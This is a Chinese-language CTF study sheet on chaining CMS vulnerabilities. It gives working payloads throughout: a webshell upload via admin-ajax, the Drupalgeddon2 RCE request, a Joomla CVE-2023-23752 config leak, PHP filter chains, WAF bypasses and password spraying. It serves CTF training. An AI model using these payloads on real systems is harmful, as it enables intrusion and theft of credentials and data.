---
title: CTF Web - CMS 与插件漏洞链
categories: ["web"]
topics:
  - WordPress 枚举
  - wp-config.php
  - 插件漏洞
  - nonce 与 admin-ajax
  - Drupal
  - Joomla
  - TYPO3/OctoberCMS/Grav
  - 后台 getshell
  - PHP filter chain
  - WAF 绕过
signals:
  - WordPress
  - wp-admin
  - wp-json
  - wp-content
  - Drupal
  - Joomla
  - plugin
  - theme
  - CMS
  - xmlrpc.php
  - admin-ajax
  - Drupalgeddon
  - configuration.php~
  - TYPO3
load_when: 页面带 wp-content/generator=WordPress、/CHANGELOG.txt 或 /administrator/ 等 CMS 特征，需要按「枚举版本 → 对插件 CVE → 后台 getshell」推进时。
---

# CTF Web - CMS 与插件漏洞链

> **适用版本**: WordPress 4.x–6.7, Drupal 7.x/8.x–10.x, Joomla 3.x–4.4, TYPO3 9–12, OctoberCMS 2–3, Grav 1.7
> **最后更新**: 2026-11-29
> **覆盖**: 三大 CMS 的指纹与版本、插件/主题 CVE 利用、后台 getshell、nonce、PHP filter chain、WAF 绕过
> **参考**: WPScan, Wordfence, VulnCheck Joomla, Drupal SA, ACSC Drupalgeddon

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [WordPress 枚举与版本定位](#wordpress-枚举与版本定位)
  - [wp-config.php 与数据库](#wp-configphp-与数据库)
  - [插件与主题漏洞](#插件与主题漏洞)
  - [nonce 与 admin-ajax](#nonce-与-admin-ajax)
  - [Drupal](#drupal)
  - [Joomla](#joomla)
  - [其他 CMS 与后台 getshell](#其他-cms-与后台-getshell)
  - [PHP filter chain 与 WAF 绕过](#php-filter-chain-与-waf-绕过)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

CMS 题的节奏固定：**先定版本，再对插件，最后拿后台**。一上来就 fuzz 目录会浪费大量时间。

1. HTML 里 `wp-content/`、`wp-includes/`、`<meta name="generator" content="WordPress 6.4.2">`；`/wp-login.php` 200。
2. `/wp-json/` 返回站点名与路由列表，`/wp-json/wp/v2/users` 常直接列用户名。
3. Drupal：`/CHANGELOG.txt`（7.x）、`/core/CHANGELOG.txt`（8+）、`X-Generator: Drupal 8 (https://www.drupal.org)`、`/sites/default/files/`。
4. Joomla：`/administrator/`、`/components/`、`<meta name="generator" content="Joomla! - Open Source Content Management">`、`configuration.php~`。
5. 其他：`/typo3/`、`/backend/`（OctoberCMS）、`/admin`（Grav）、`/umbraco/`；版本补充 `/readme.html`、`/license.txt`、静态资源 `?ver=`。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| `/wp-json/wp/v2/users` 返回数组 | REST API 开放 | 收集用户名做密码喷洒 |
| `/?author=1` 301 到 `/author/admin/` | 作者归档枚举可用 | 遍历 id 拿全部账号 |
| `/wp-content/plugins/<slug>/readme.txt` 200 | 插件目录可读 | 读 `Stable tag` 定版本 |
| `/CHANGELOG.txt` 200 | Drupal 7 | 查 CVE-2018-7600 |
| `configuration.php~` 200 | Joomla 备份配置 | 直接读 DB 账号密码 |

---

## 核心知识点

### WordPress 枚举与版本定位

| 目标 | 请求 | 产出 |
|------|------|------|
| 核心版本 | `/readme.html`、`<meta generator>`、`/wp-includes/css/dashicons.min.css?ver=6.4.2` | 6.x 精确版本 |
| 用户列表 | `/wp-json/wp/v2/users`、`/?author=1`、`/wp-json/wp/v2/users?per_page=100` | id/name/slug |
| 插件清单 | `/wp-content/plugins/<slug>/readme.txt` → `Stable tag:` | 插件精确版本 |
| 主题清单 | `/wp-content/themes/<slug>/style.css` → `Version:` | 主题版本 |
| 备份 | `/wp-config.php.bak`、`/.wp-config.php.swp`、`/wp-content/backup-*.sql` | 源码与 DB |

`xmlrpc.php` 两个用法：`system.multicall` 一次提交上百个密码（绕过登录限速）；`pingback.ping` 发起 SSRF（`<methodName>pingback.ping</methodName>` 带两个 URL）。

`/wp-json/wp/v2/users` 在 4.7+ 默认开放，只返回 `id/name/slug/description`，**不含邮箱**，但足够做用户名枚举；`?per_page=100` 一次拉全。

### wp-config.php 与数据库

正常访问 `/wp-config.php` 返回空白（PHP 执行），所以找备份与编辑器残留：

```
/wp-config.php.bak      /wp-config.php.old      /wp-config.php~
/wp-config.php.save     /.wp-config.php.swp     /wp-config.txt
/wp-content/debug.log   /wp-content/uploads/     /wp-content/upgrade/
```

拿到 `DB_NAME/DB_USER/DB_PASSWORD/DB_HOST` 后连 MySQL：`mysql -h host -u user -p db`，读 `wp_users.user_pass`（`$P$`/`$wp$2y$` phpass 哈希，用 `hashcat -m 400`）。表前缀可能不是 `wp_`，配置里 `$table_prefix` 给答案。

`wp-config.php` 里还有 `AUTH_KEY`/`SECURE_AUTH_KEY`/`LOGGED_IN_KEY`/`NONCE_KEY`（各 8 个），拿到它们可以离线伪造：登录 Cookie（`wordpress_logged_in_<hash>`）、密码重置 token、nonce。

### 插件与主题漏洞

| 类型 | 典型入口 | 利用 |
|------|----------|------|
| 任意文件上传 | 未授权 `admin-ajax.php?action=xxx_upload` | 传 `.php` 或 zip 解压 |
| SQL 注入 | `?id=`、`?s=`、`admin-ajax` 的 `$_POST` 拼接 | `UNION` 读 `wp_users` |
| 本地文件包含 | `?file=`、模板 `include` | 读 `wp-config.php` / 日志 |
| 选项更新 | `update_option` 无校验 | 改 `siteurl` 触发 SSRF，或写 `users_can_register` |
| 反序列化 | `maybe_unserialize` | POP 链见 `web-php-tricks.md` |

定位方法：`/wp-content/plugins/` 目录列表或 readme 文件名 → WPScan 数据库 → 对 CVE。WordPress 插件漏洞的通用节奏是「未授权 AJAX action + 缺 nonce 校验」，直接在 `admin-ajax.php` 上打：

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=x

--x
Content-Disposition: form-data; name="action"

plugin_upload
--x
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/png

<?php system($_GET[0]);?>
--x--
```

注意 `admin-ajax.php` 在**未登录时也响应** `action` 已注册的钩子（`wp_ajax_nopriv_*`），这是「未授权」的根源。

### nonce 与 admin-ajax

nonce 不是随机数，是 `wp_create_nonce($action)` 用 `NONCE_KEY` 与用户会话算出的 HMAC，生命周期 12–24 小时，同一个 `action` 在同会话内固定。获取途径：

- 页面内联 `<script>`：`var ajax_object = {"ajax_url":"...","nonce":"a1b2c3"}`；
- `wpApiSettings.nonce`（存在 `wp-api-request` 脚本时）；
- 后台页面 `_wpnonce` 隐藏字段；
- 已泄露的 `wp-config.php` 里的 `NONCE_KEY` 可离线算。

有了 nonce 就能调需要 `check_ajax_referer` 的 action；反过来，插件里若 `check_ajax_referer` 参数写成 `false` 或漏传，nonce 校验直接失效。判断方式：不带 nonce 请求，返回 `-1` 是校验生效，返回业务数据是失效。

### Drupal

| 版本 | 指纹 | 主攻 |
|------|------|------|
| 7.x | `/CHANGELOG.txt` 首行 `Drupal 7.x` | CVE-2018-7600（Drupalgeddon2） |
| 8.3–8.5 | `/core/CHANGELOG.txt` | CVE-2018-7600 同源 |
| 8.6+ | `X-Generator`、`/core/lib/Drupal.php` 的 `VERSION` | CVE-2019-6340（REST RCE）、CVE-2018-7602 |

CVE-2018-7600（Drupalgeddon2，Drupal 7 <7.58、8.3 <8.3.9、8.4 <8.4.6、8.5 <8.5.1）是把渲染数组注入到表单 API：`#post_render` / `#markup` 可用时直接 `exec`。公开利用形如：

```http
POST /user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax HTTP/1.1
Content-Type: application/x-www-form-urlencoded

form_id=user_register_form&_drupal_ajax=1&mail[#post_render][]=exec&mail[#type]=markup&mail[#markup]=id
```


CVE-2018-7602（Drupalgeddon3）是 7600 的补丁绕过，需要已登录或有 `?q=` 注入点，利用门槛更高。Drupal 8.6.0–8.6.9 的 CVE-2019-6340 走 REST `node` 接口 + `#pre_render`，需 `hal` 模块启用。

### Joomla

| 入口 | 说明 |
|------|------|
| `/configuration.php~` | 编辑器备份，直接泄露 DB 凭据、`$secret` |
| `/administrator/` | 后台，默认口令 `admin:admin` 常见 |
| `/api/index.php/v1/config/application?public=true` | CVE-2023-23752 未授权配置泄露 |
| `/components/com_xxx/` | 组件自身漏洞 |
| `?option=com_users&view=registration` | 注册/找回密码面 |
| `/templates/<tpl>/` | 模板目录，可写则 getshell |

CVE-2023-23752 影响 4.0.0–4.2.7：`/api/index.php/v1/config/application?public=true` 因 improper access check 返回 JSON，含 `username`、`password`、`host`。拿到 DB 凭据后进 `#__users`（`joomla_users`）改管理员密码（`$2y$` bcrypt），或直接改模板：`/administrator/index.php?option=com_templates&view=template&id=<id>&file=L2luZGV4LnBocA==`。修复版本 4.2.8。


### 其他 CMS 与后台 getshell

| CMS | 指纹 | getshell |
|-----|------|----------|
| TYPO3 | `/typo3/`、`/typo3conf/`、`INSTALL.md` | 后台「Filelist」上传 `.php`；老版本 `index.php?id=` 反序列化（未验证具体 CVE） |
| OctoberCMS | `/backend/`、`/modules/`、`X-Powered-By` 无 | 后台 `System > Updates` 装插件；2.x 有上传校验 CVE（未验证） |
| Grav | `/admin`、`/system/`、`user/config/site.yaml` | 后台 Pages 编辑写 Twig，`{{ system('id') }}` |
| Umbraco | `/umbraco/`、`/App_Plugins/` | 后台模板编辑写 `.cshtml` |

后台 getshell 的四条路，优先级从高到低：

1. **主题/模板编辑**：`/wp-admin/theme-editor.php` 直接改 `404.php`；`DISALLOW_FILE_EDIT` 定义后失效。
2. **插件上传 zip**：`/wp-admin/plugin-install.php?tab=upload`，zip 内放 `shell.php`，装完在 `/wp-content/plugins/<slug>/`。
3. **媒体库**：只允许白名单 MIME，改 `Content-Type` 无效则试 `.phtml`/`.php5` 或配 `.htaccess`。
4. **配置写文件**：改 `theme_mods`、自定义 CSS（`custom_css` 选项）写 `</style><?php ...`，配合 LFI 或 `include`。

Grav 的 Twig 后台更直接：`{{ system('cat /flag') }}`，因为 Grav 的 Twig 默认开放 `system` 函数（受 `system.enabled` 控制）。

### PHP filter chain 与 WAF 绕过

CMS 场景下 `php://filter` 链用于「只能 include 不能上传」时把任意文件变成代码：

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET[0]);?>' 
# 产出 php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|.../resource=/etc/passwd
```

把整串塞进 `?file=`/`?template=` 即执行；要求目标存在 `include`/`require` 且 `allow_url_include` 无关（filter 链是本地流）。前提是 PHP 版本 ≥5.4 且 iconv 扩展存在。

WAF 绕过的四个层面：

| 层面 | 手法 |
|------|------|
| 路径 | `%2e%2e/`、双写 `....//`、`..%252f`、大小写 `/Wp-Admin/` |
| 参数 | HTTP 参数污染 `?id=1&id=2'`、`id[]=1`、`;` 分隔 |
| 编码 | UTF-16/GBK 宽字节、`%00` 截断（PHP <5.3.4） |
| 传输 | `multipart/form-data` 拆 payload、chunked、`X-Forwarded-For: 127.0.0.1` 骗 IP 白名单 |

---

## 攻击链与解题流程

**Step 1 定型**：看 generator、静态路径、`/wp-json/`、`/CHANGELOG.txt`、`/administrator/`，确定 CMS 与主版本。

**Step 2 枚举**：用户、插件、主题、备份文件、`xmlrpc.php`、`/wp-json/wp/v2/users`。同时跑 `wpscan --url http://target -e ap,at,u`（无 key 也能跑基础枚举）。

**Step 3 对版本**：插件 `Stable tag` + CVE 数据库；核心版本低于补丁线就走公开 exp。

**Step 4 拿权限**：

| 已有 | 路线 |
|------|------|
| DB 凭据 | 改 `wp_users.user_pass`，或改 Joomla 模板 |
| 管理员口令 | 直接登录，主题编辑器 getshell |
| 未授权上传 | 传 `.php`，注意 MIME 与目录执行权限 |
| LFI | `php://filter` 链或读 `wp-config.php` |
| SQLi | `UNION` 读 `user_pass`，离线爆破 |

**Step 5 回显**：写 `shell.php` 到 `/wp-content/uploads/`（该目录默认允许执行 PHP），`curl 'http://target/wp-content/uploads/shell.php?0=cat+/flag'`。

| 现象 | 原因 | 处理 |
|------|------|------|
| 后台 302 到登录 | Cookie 名/前缀不对 | 用 `wordpress_logged_in_<hash>` 全名 |
| 插件目录 403 | 禁目录列表但文件可读 | 直接猜 `readme.txt` 路径 |

---

## 常见变体与绕过

- **多站点（Multisite）**：`wp-config.php` 有 `MULTISITE`，表前缀 `wp_2_`，枚举路径带 `/site2/`。
- **反向代理后**：`X-Forwarded-Host` 影响 `siteurl` 与密码重置链接，可劫持重置邮件。
- **`DISALLOW_FILE_MODS`**：插件安装与主题编辑都关闭，转媒体上传或数据库写 `active_plugins`。
- **WP 6.x 的 REST 鉴权**：`wp-json` 写操作要 `X-WP-Nonce`，从 `/wp-json/` 首页 HTML 里拿。
- **Joomla 4 的 API token**：`/api/index.php/v1/users` 需 Bearer，泄露的 `$secret` 可签。
- **Drupal 反代**：`X-Forwarded-For` 影响 `ip_address()`，可绕 flood 限制。

---

## 工具与脚本模板

**WPScan**：

```bash
wpscan --url http://target --enumerate vp,vt,u --plugins-detection aggressive \
       --api-token $WPSCAN_TOKEN -o wp.txt
```

**Joomla CVE-2023-23752**：

```bash
curl -s 'http://target/api/index.php/v1/config/application?public=true' | jq .
```

其他：`droopescan`（Drupal/Joomla/SilverStripe）、`cmseek`（CMS 识别）、`php_filter_chain_generator`、`hashcat -m 400`（phpass）。

---

## 易错点与验证

1. `readme.html` 在新版可能被删，版本以静态资源 `?ver=` 为准。
2. `/wp-json/wp/v2/users` 被插件关闭时，`?author=1` 的 301 仍可枚举。
3. 插件 readme 的 `Stable tag` 是发布版本，未必等于线上版本（有的站不更新）。
4. `wp-config.php` 直接访问是空白页，别据此判断「不存在」。
5. `admin-ajax.php` 的 action 名与插件函数名不同，需从源码/JS 里找。
6. nonce 与用户会话绑定，换 Cookie 后旧 nonce 立即失效。
7. 上传成功但 `shell.php` 返回源码 → 目录未开 PHP 执行，改传 `.phtml` 或找可执行目录。

验证顺序：版本确认 → 漏洞 exp 复现（回显 `id`）→ 写文件落地 → 读 flag。

---

## 进阶方向

- **供应链**：主题/插件市场包被投毒，改 `functions.php` 即持久化。
- **数据库直连**：拿到 DB 后改 `wp_options` 的 `siteurl` 触发 SSRF，或写 `active_plugins` 启用恶意插件。
- **对象注入**：`maybe_unserialize` + POP 链（见 `web-php-tricks.md`），比上传更隐蔽。
- **缓存投毒**：`X-Forwarded-Host` + 页面缓存可打到所有访客。
- **多 CMS 并存**：子目录里可能还有第二个 CMS，`/blog/`、`/old/` 都值得扫。

---

## 参考来源

- [WordPress REST API — Users](https://developer.wordpress.org/rest-api/reference/users/) — 访问于 2026-11-29
- [WPScan — WordPress Vulnerability Database](https://wpscan.com/) — 访问于 2026-11-29
- [Wordfence — 30,000 WordPress Sites Affected by Arbitrary File Upload](https://www.wordfence.com/blog/2025/02/30000-wordpress-sites-affected-by-arbitrary-file-upload-vulnerability-in-security-malware-scan-by-cleantalk-wordpress-plugin/) — 访问于 2026-11-29
- [VulnCheck — Joomla for RCE (CVE-2023-23752)](https://www.vulncheck.com/blog/joomla-for-rce) — 访问于 2026-11-29
- [Acceis — exploit-CVE-2023-23752](https://github.com/Acceis/exploit-CVE-2023-23752) — 访问于 2026-11-29
- [Drupal SA-CORE-2018-002 (Drupalgeddon2)](https://www.drupal.org/sa-core-2018-002) — 访问于 2026-11-29
- [ruthvikvegunta — Drupalgeddon2 exploit](https://github.com/ruthvikvegunta/Drupalgeddon2) — 访问于 2026-11-29
- [WordPress Developer Handbook — Hardening WordPress](https://developer.wordpress.org/advanced-administration/security/hardening/) — 访问于 2026-11-29
